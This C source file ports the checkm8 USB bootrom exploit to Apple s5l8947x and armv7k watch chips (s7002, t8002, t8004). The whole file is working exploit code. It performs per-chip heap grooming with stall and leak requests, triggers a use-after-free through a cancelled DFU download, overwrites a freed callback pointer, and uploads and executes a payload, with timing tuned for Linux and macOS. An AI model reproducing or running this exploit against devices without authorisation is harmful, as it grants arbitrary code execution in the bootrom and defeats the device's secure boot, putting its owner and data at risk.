/* s5l8947x (0x8947) and armv7k watch (s7002, t8002, t8004) checkm8.
 * Ports iPwnder32's Linux-reliable stall-and-leak flows (originally from
 * obscurantistic_checkm8 / checkwatch / ipwndfu) onto the shared usb.c layer.
 * gaster's generic checkm8 flow does not win on these chips over libusb (and
 * upstream gaster never supported t8002/t8004); these sequences do. The payload
 * is assembled from source (payloads/checkm8_armv7.S + payloads/usb_0xA1_2_armv7.S)
 * using checkwatch's construction. */
#include "checkm8_8947_watch.h"
#include "dfu.h"
#include "payload.h"
#include "util.h"
#include <inttypes.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

#define WATCH_LEAK_LEN     (3 * USB_LEAK_LEN)
#define WATCH_NO_LEAK_LEN  (WATCH_LEAK_LEN + 1)

/* armv7k watch groom: config_hole no_leaks and config_overwrite_pad come from the config
 * table. s7002 from iPwnder32/checkwatch, t8002/t8004 from axi0mX ipwndfu. */
typedef struct {
	uint16_t cpid;
	bool leak_after_hole;    /* t800x: stall, hole, leak, no_leak; s7002: stall, leak, hole */
	int leak;                /* leaks between the stall and the overwrite */
	unsigned macos_stall_ns; /* macOS stall cancel wait */
	unsigned macos_abort_ns; /* macOS UaF cancel wait; t8004 needs ~60us so the push stalls */
	size_t overwrite_len;    /* zeroed io_request with its callback (+20) at insecure_memory_base */
} watch_config_t;

static const watch_config_t watch_configs[] = {
	{ 0x7002, false, 3, 100000, 100, 24 },
	{ 0x8002, true, 1, 100000, 40000, 28 },
	{ 0x8004, true, 1, 100000, 60000, 28 },
};

/* macOS times out the first request after a cancelled transfer. Spend it on a
 * sacrificial GET_STATUS so the UaF's follow-up CLR_STATUS lands instead of eating it. */
static void
absorb_post_cancel(usb_handle_t *h) {
	uint8_t st[6];
	int r;

	if(!h->macos_flow) {
		return;
	}
	r = usb_ctrl(h, DFU_REQ_IN, DFU_GET_STATUS, 0, 0, st, sizeof(st), 100);
	DBG("checkm8: post-cancel GET_STATUS -> %d\n", r);
}

/* iPwnder32 heap groom, on the shared usb.c groom requests. */
static bool
s5l8947x_stall_and_leak(usb_handle_t *h) {
	usb_req_stall(h);
	/* The s5l8947x can drop the stall if the next SETUP follows within a few
	 * microseconds; keep a short gap (as macOS leaves) before leaking. */
	sleep_ms(1);
	return usb_req_leak(h, USB_LEAK_LEN) < 0;
}

static bool
checkm8_exploit_s5l8947x(usb_handle_t *h, const device_config_t *cfg) {
	uint8_t buf[DFU_MAX_TRANSFER_SZ], overwrite[DFU_MAX_TRANSFER_SZ];
	uint8_t payload[0x300];
	size_t payload_len, i, addr_offset, overwrite_len;
	int sent;

	memset(buf, 0, sizeof(buf));

	DBG("checkm8: iPwnder32 flow (8947)\n");
	DBG("checkm8: heap groom\n");
	if(!s5l8947x_stall_and_leak(h)) {
		fputs("ERROR: device ignored the stall request, re-enter DFU and retry.\n", stderr);
		return false;
	}
	for(i = 1; i < cfg->cm8.config_large_leak; ++i) {
		if(usb_req_leak(h, USB_LEAK_LEN) >= 0) {
			fprintf(stderr, "ERROR: stall was lost after %zu leaks, re-enter DFU and retry.\n", i);
			return false;
		}
	}
	usb_req_leak(h, USB_NO_LEAK_LEN);

	DBG("checkm8: reset\n");
	if(!usb_reconnect(h, USB_RESET, 0.0, USB_EXPLOIT_TIMEOUT)) {
		fputs("ERROR: device disappeared after leak stage.\n", stderr);
		return false;
	}

	DBG("checkm8: UaF\n");
	sent = usb_async_cancel(h, DFU_REQ_OUT, DFU_DNLOAD, 0, 0, buf, sizeof(buf), 0);
	if(sent < 0 || (size_t)sent > cfg->cm8.config_overwrite_pad) {
		fputs("ERROR: failed to trigger UaF.\n", stderr);
		return false;
	}
	absorb_post_cancel(h);
	DBG("checkm8: CLR_STATUS\n");
	usb_ctrl(h, DFU_REQ_OUT, DFU_CLR_STATUS, 0, 0, NULL, 0, 100);
	if(!usb_reconnect(h, USB_NO_RESET, 0.25, USB_EXPLOIT_TIMEOUT)) {
		fputs("ERROR: device disappeared after UaF trigger.\n", stderr);
		return false;
	}

	DBG("checkm8: overwrite\n");
	if(!s5l8947x_stall_and_leak(h)) {
		fputs("ERROR: device ignored the stall request before overwrite, re-enter DFU and retry.\n", stderr);
		return false;
	}
	addr_offset = cfg->cm8.config_overwrite_pad - (size_t)sent;
	overwrite_len = addr_offset + 8;
	memset(overwrite, 0, overwrite_len);
	put_le(overwrite + addr_offset, cfg->cm8.insecure_memory_base, 4);
	usb_ctrl(h, 0, 0, 0, 0, overwrite, (uint16_t)overwrite_len, 100);

	DBG("checkm8: payload upload\n");
	if((payload_len = build_armv7_checkm8_payload(cfg, payload, sizeof(payload))) == 0) {
		return false;
	}
	dfu_send(h, payload, payload_len, 100);

	DBG("checkm8: execute\n");
	if(!usb_reconnect(h, USB_RESET, 0.0, USB_EXPLOIT_TIMEOUT)) {
		fputs("ERROR: device disappeared after sending payload.\n", stderr);
		return false;
	}
	return h->pwned;
}

/* While the stall holds every leak/no_leak times out; one that completes means
 * the queue drained and the groom is broken (fatal in every traced s7002 run). */
static bool
watch_groom_req(usb_handle_t *h, uint16_t len, int *n) {
	if(usb_req_leak(h, len) >= 0) {
		fprintf(stderr, "ERROR: stall was lost after %d groom requests, re-enter DFU and retry.\n", *n);
		return false;
	}
	++*n;
	return true;
}

/* armv7k watch checkm8 (s7002, t8002, t8004): ipwndfu/checkwatch's flow, plus a
 * gap after each stall and a check on every groom request. */
static bool
checkm8_exploit_watch(usb_handle_t *h, const device_config_t *cfg, const watch_config_t *wc) {
	uint8_t buf[DFU_MAX_TRANSFER_SZ], overwrite[28];
	uint8_t payload[0x300];
	size_t payload_len, i;
	/* macOS submits via libusb's event thread, so a short wait cancels the stall before it lands. */
	unsigned stall_ns = env_u("PWNAGE_WATCH_STALL_NS", h->macos_flow ? wc->macos_stall_ns : 10);
	unsigned abort_ns = env_u("PWNAGE_WATCH_ABORT_NS", h->macos_flow ? wc->macos_abort_ns : 100);
	/* Gap after each stall before the next SETUP, as 8947 (1ms) and A6 (100us)
	 * need; C otherwise follows within us, where checkwatch's Python had slack. */
	unsigned gap_us = env_u("PWNAGE_WATCH_STALL_GAP_US", 1000);
	uint16_t padding = (uint16_t)cfg->cm8.config_overwrite_pad, pad;
	int sent, n = 0;

	memset(buf, 'A', sizeof(buf));
	memset(overwrite, 0, sizeof(overwrite));
	put_le(overwrite + 20, cfg->cm8.insecure_memory_base, 4);

	DBG("checkm8: iPwnder32 flow (watch, stall %u ns, abort %u ns, gap %u us)\n", stall_ns, abort_ns, gap_us);
	DBG("checkm8: heap groom\n");
	usb_req_leak_cancel(h, WATCH_LEAK_LEN, stall_ns);   /* stall */
	usleep(gap_us);
	if(!wc->leak_after_hole && !watch_groom_req(h, WATCH_LEAK_LEN, &n)) {
		return false;
	}
	for(i = 0; i < cfg->cm8.config_hole; ++i) {
		if(!watch_groom_req(h, WATCH_NO_LEAK_LEN, &n)) {
			return false;
		}
	}
	if(wc->leak_after_hole && (!watch_groom_req(h, WATCH_LEAK_LEN, &n) || !watch_groom_req(h, WATCH_NO_LEAK_LEN, &n))) {
		return false;
	}

	DBG("checkm8: reset\n");
	if(!usb_reconnect(h, USB_RESET, 0.0, USB_EXPLOIT_TIMEOUT)) {
		fputs("ERROR: device disappeared after heap grooming.\n", stderr);
		return false;
	}

	/* Measure what the aborted download actually sent and complete the follow-up
	 * to a constant total (gaster checkm8_stage_setup / a6): a stray packet that
	 * slips out before the cancel would otherwise leave a variable-sized free. */
	sent = usb_async_cancel(h, DFU_REQ_OUT, DFU_DNLOAD, 0, 0, buf, sizeof(buf), abort_ns);
	if(sent < 0) {
		sent = 0;
	}
	pad = (uint16_t)sent < padding ? (uint16_t)(padding - (uint16_t)sent) : 0;
	DBG("checkm8: UaF sent=0x%x pad=0x%x\n", (unsigned)sent, (unsigned)pad);
	if(pad != 0) {
		usb_ctrl(h, 0, 0, 0, 0, buf, pad, 10);
	}
	/* macOS leaves EP0 stalled after the padding push, which fails the CLR_STATUS (t8004 0/6). */
	if(h->macos_flow) {
		libusb_clear_halt(h->device, 0x80);
		libusb_clear_halt(h->device, 0x00);
	}
	DBG("checkm8: CLR_STATUS\n");
	usb_ctrl(h, DFU_REQ_OUT, DFU_CLR_STATUS, 0, 0, NULL, 0, 0);
	if(!usb_reconnect(h, USB_NO_RESET, 0.5, USB_EXPLOIT_TIMEOUT)) {
		fputs("ERROR: device disappeared after UaF trigger.\n", stderr);
		return false;
	}

	DBG("checkm8: overwrite\n");
	usb_req_stall(h);
	usleep(gap_us);
	for(i = 0; i < (size_t)wc->leak; ++i) {
		usb_req_leak(h, USB_LEAK_LEN);
	}
	usb_ctrl(h, 0, 0, 0, 0, overwrite, (uint16_t)wc->overwrite_len, 100);

	DBG("checkm8: payload upload\n");
	if((payload_len = build_armv7_checkm8_payload(cfg, payload, sizeof(payload))) == 0) {
		return false;
	}
	dfu_send(h, payload, payload_len, 100);

	DBG("checkm8: execute\n");
	if(!usb_reconnect(h, USB_RESET, 0.0, USB_EXPLOIT_TIMEOUT)) {
		fputs("ERROR: device disappeared after sending payload.\n", stderr);
		return false;
	}
	return h->pwned;
}

bool
checkm8_8947_watch_pwn(usb_handle_t *handle, const device_config_t *cfg) {
	size_t i;

	puts("*** checkm8 exploit by axi0mX ***");
	if(!usb_require_old_scheme(handle, cfg)) {
		return false;
	}
	if(!usb_acquire(handle, USB_EXPLOIT_TIMEOUT)) {
		return false;
	}
	for(i = 0; i < sizeof(watch_configs) / sizeof(watch_configs[0]); ++i) {
		if(watch_configs[i].cpid == cfg->cpid) {
			return checkm8_exploit_watch(handle, cfg, &watch_configs[i]);
		}
	}
	return checkm8_exploit_s5l8947x(handle, cfg);
}
